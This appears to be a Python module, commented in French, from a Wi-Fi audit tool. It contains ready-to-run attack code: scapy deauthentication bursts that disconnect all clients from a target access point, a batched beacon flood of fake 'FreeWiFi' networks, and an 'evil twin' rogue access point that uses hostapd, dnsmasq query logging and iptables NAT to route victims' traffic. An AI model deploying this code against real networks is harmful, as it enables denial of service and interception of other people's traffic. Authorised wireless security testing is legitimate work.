"""
Émission : les trois actions qui font vraiment du bruit radio.

Le flood groupe les trames par lots : même effet, bien plus vite. Chaque processus lancé
laisse son PID dans audits_wifi/jumeau.pid, pour que « arrête le jumeau » puisse le tuer.
"""

import os
import random
import shutil
import string
import subprocess
import time

import actions
from . import plateforme

try:
    from scapy.all import Dot11, Dot11Beacon, Dot11Deauth, Dot11Elt, RadioTap, RandMAC, sendp
    SCAPY = True
except ImportError:
    SCAPY = False

FICHIER_PID = "jumeau.pid"


def _exiger_scapy():
    if not SCAPY:
        raise actions.ActionErreur("L'émission a besoin de scapy : pip install -r requirements_wifi.txt")


def deauth_en_rafale(iface, bssid, tours=20, nombre=3):
    _exiger_scapy()
    for _ in range(int(tours)):
        sendp(RadioTap()
              / Dot11(type=0, subtype=12, addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)
              / Dot11Deauth(reason=7),
              iface=iface, count=nombre, inter=0.05, verbose=False)
        time.sleep(0.3)
    return tours * nombre


def flood_balises(iface, duree=30, prefixe="FreeWiFi", lot=20):
    """Émet par lots de `lot` trames toutes les 0,4 s : même effet, bien plus vite."""
    _exiger_scapy()
    fin = time.time() + int(duree)
    emises = 0
    while time.time() < fin:
        paquets = []
        for _ in range(lot):
            ssid = prefixe + "-" + "".join(random.choices(string.digits, k=4))
            paquets.append(RadioTap()
                           / Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                                   addr2=str(RandMAC()), addr3=str(RandMAC()))
                           / Dot11Beacon(cap=0x0411)
                           / Dot11Elt(ID=0, info=ssid)
                           / Dot11Elt(ID=1, info=b"\x82\x84\x8b\x96")
                           / Dot11Elt(ID=3, info=b"\x06"))
        sendp(paquets, iface=iface, inter=0.02, verbose=False)
        emises += lot
        time.sleep(0.4)
    return emises


def jumeau(iface, ssid, canal, amont):
    """Monte l'AP jumeau. Renvoie (processus hostapd, dossier) ; le PID est noté pour l'arrêt."""
    if plateforme.systeme() != "linux":
        raise actions.ActionErreur("Le jumeau demande hostapd : Linux uniquement (WSL ou machine Linux).")
    for outil in ("hostapd", "dnsmasq", "iptables"):
        if shutil.which(outil) is None:
            raise actions.ActionErreur("Outil manquant pour le jumeau : " + outil + ".")

    dossier = plateforme.dossier_audits() / "jumeau"
    dossier.mkdir(parents=True, exist_ok=True)
    hostapd_conf = dossier / "hostapd.conf"
    hostapd_conf.write_text(
        "interface=" + iface + "\ndriver=nl80211\nssid=" + ssid + "\nhw_mode=g\nchannel=" + str(canal) + "\n"
        "wmm_enabled=1\nauth_algs=1\nignore_broadcast_ssid=0\n", encoding="utf-8")

    dns_conf = dossier / "dnsmasq.conf"
    dns_conf.write_text(
        "interface=" + iface + "\ndhcp-range=10.66.0.10,10.66.0.200,12h\ndhcp-option=3,10.66.0.1\n"
        "dhcp-option=6,10.66.0.1\nserver=1.1.1.1\nlog-queries\n", encoding="utf-8")

    plateforme.radio(iface).mode_point_acces()
    plateforme._lancer(["ip", "addr", "add", "10.66.0.1/24", "dev", iface], verifier=False)
    plateforme._lancer(["sysctl", "-w", "net.ipv4.ip_forward=1"], verifier=False)
    if amont:
        plateforme._lancer(["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", amont, "-j", "MASQUERADE"],
                           verifier=False)
    subprocess.Popen(["dnsmasq", "-C", str(dns_conf), "--no-daemon"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(0.5)
    processus = subprocess.Popen(["hostapd", str(hostapd_conf)])
    (plateforme.dossier_audits() / FICHIER_PID).write_text(str(processus.pid), encoding="utf-8")
    plateforme.oublier_cache()
    return processus, dossier


def arreter_jumeau():
    """Tue hostapd et dnsmasq du jumeau. Renvoie True si quelque chose tournait."""
    fichier = plateforme.dossier_audits() / FICHIER_PID
    if not fichier.is_file():
        return False
    try:
        pid = int(fichier.read_text(encoding="utf-8").strip())
    except (ValueError, OSError):
        fichier.unlink(missing_ok=True)
        return False
    for signal_ in (15, 9):
        try:
            os.kill(pid, signal_)
        except ProcessLookupError:
            break
        except OSError:
            pass
        time.sleep(0.6)
    plateforme._lancer(["pkill", "-f", "dnsmasq -C"], verifier=False)
    fichier.unlink(missing_ok=True)
    plateforme.oublier_cache()
    return True